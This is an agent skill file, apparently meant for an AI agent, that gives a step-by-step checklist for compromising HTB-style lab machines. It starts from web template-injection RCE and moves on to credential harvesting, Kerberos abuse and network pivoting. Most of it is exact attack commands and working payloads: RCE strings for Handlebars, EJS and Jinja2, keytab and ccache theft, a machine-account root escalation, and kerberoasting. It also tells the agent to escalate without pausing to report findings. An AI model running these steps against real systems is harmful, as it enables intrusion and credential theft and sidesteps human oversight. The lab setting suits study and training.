---
name: web-rce-speedrun
description: >
  Speedrun checklist for HTB-style boxes: from zero to user+root flags via a
  web-app entry (SSTI/RCE) and internal pivot. Load at task start on any
  machines-lab target. Mechanical steps, exact commands, no taxonomy loops.
  Target: user+root in under 2 hours. Follow top to bottom; skip nothing; do
  not parallelize into many small intents — run ONE deep-work intent.
---

# Web RCE Speedrun (user+root < 2h)

Run ONE intent. Batch actions. File facts in batches at phase ends, not per
probe. If a step's verdict is negative after its timebox, move on — do not
write a wait report; the checklist IS the decision.

## Phase A — Fingerprint + surface (15 min, parallel-friendly)

```bash
PORTS: nmap -Pn -n --open -sT -p- --min-rate 2000 <IP> -oA ports   # 22+80 typical
WEB:   whatweb http://<IP>/ ; curl -sI http://<IP>/
VHOST: ffuf -w /opt/wordlists/common.txt -H 'Host: FUZZ.<domain>' -u http://<IP>/ -fs <size>
DIRS:  feroxbuster -u http://<IP>/ -w /opt/wordlists/common.txt --depth 2 -q
```
- Read /robots.txt, every /js bundle (engine fingerprints, API routes, comments).
- Register + login immediately (registration is usually open). Note password
  policy for later hash-cracking wordlist shaping.

## Phase B — Field inventory + SSTI detection (20 min)

1. List EVERY user-controlled field that renders anywhere (profile fields,
   messages, story/backstory, titles, notes — incl. second-order views).
2. Per field: submit marker + math probe + syntax probe:
   `A7x{{7*7}}B7x` `A7x<%= 7*7 %>B7x` `A7x${7*7}B7x` `A7x#{7*7}B7x`
   → whichever renders 49 identifies engine + source-reach.
3. Malformed-syntax throw (`{{#if}}` alone) = compile-path confirmed.
4. Pick the engine's standard UNSANDBOXED RCE payload (assume unsandboxed
   unless proven otherwise THIS box):
   - Handlebars: `{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{/with}}{{/with}}{{/with}}` + constructor-chain variants.
   - EJS/app-level: `<%= process.env %>` / `process.mainModule.require('child_process').execSync('id').toString()`.
   - Jinja2: `{{ cycler.__init__.__globals__.os.popen('id').read() }}`.
   - Lodash/Underscore: `<%= x %>` shapes via template options.
5. RCE proof = command output rendered in a response (in-band). Immediately:
   `id; hostname; cat /proc/self/environ; ls -la /`

## Phase C — Loot → internal creds (20 min)

```bash
cat /proc/self/environ; env; ls -la /app /srv /opt 2>/dev/null
grep -rE 'pass|secret|key|token' /app --include='*.{js,json,env,yml,py}' -l
# DB with harvested creds:
mysql -h127.0.0.1 -u<user> -p<pass> -e 'show databases; select * from <users>;'
# or sqlite: find / -name '*.db' -o -name '*.sqlite*' 2>/dev/null
```
- Dump user records → hashcat -m <format> offline (rockyou + app-themed
  additions: character names, campaign terms from page content).
- Crack → SSH with cracked creds. If app user == ssh user fails, try all
  dumped usernames.

## Phase D — Linux host post-exploitation (15 min)

```bash
/opt/tools/linpeas.sh -q 2>/dev/null | head -80     # or curl local
id; sudo -n -l; cat /etc/krb5.conf 2>/dev/null
klist -k -t /etc/krb5.keytab 2>/dev/null            # machine/service keys
ls -la /tmp/krb5cc_* 2>/dev/null; echo $KRB5CCNAME
ls -la /var/lib/sss/db/ /var/lib/sss/secrets/ 2>/dev/null
ip addr; ip route                                    # internal subnet map
ss -tunlp                                            # internal-only services
```
- Harvest: keytab → machine/service NT hashes (impacket -k -no-pass);
  ccache → impersonate; SSSD cache → hashes; history → internal hosts.
- **Dollar Ticket check** (domain-joined + MachineAccountQuota>0 + GSSAPI ssh):
  `addcomputer.py -k <dom>/u:p -computer-name root -computer-pass P@ss` then
  `kinit 'root$'` → `ssh -o GSSAPIAuthentication=yes root@<host>` = instant root.

## Phase E — Pivot + AD (whatever remains)

- ligolo-ng: `ligolo-proxy -selfcert` (worker) ← `ligolo-agent -connect <worker>:11601 -ignore-cert` (foothold);
  `ip route add <internal>/24 dev ligolo` on worker. Then internal nmap/netexec directly.
- DC found (88/389/445): bloodhound-python → shortest-path-to-DA; kerberoast
  (GetUserSPNs -request → hashcat -m 13100); AS-REP (GetNPUsers → -m 18200).
- Self-hosted Git w/ CI: harvest runner identity (systemd env lines, app.ini,
  config.toml) → CI workflow/approval logic flaws → runner = privileged exec.
- Flag files: `dir C:\Users\*\Desktop\user.txt` equivalents; Linux:
  `find / -name 'user.txt' -o -name 'root.txt' 2>/dev/null`.
- Read user.txt/root.txt THE MOMENT the account allows; record verbatim.

## Anti-bureaucracy rules (binding for speedruns)

- ONE deep-work intent; no wait reports; no patrol summaries mid-run.
- Facts: one batched record per phase (A-F), not per probe.
- No taxonomy/gadget-class loops: first working payload wins, escalate at once.
- No online password spraying unless the path explicitly requires it AND the
  operator authorized it — offline cracking of dumped hashes instead.
- If RCE works: NEVER stop to file the finding before reading /etc/passwd,
  environ, and the flag locations in the same session.
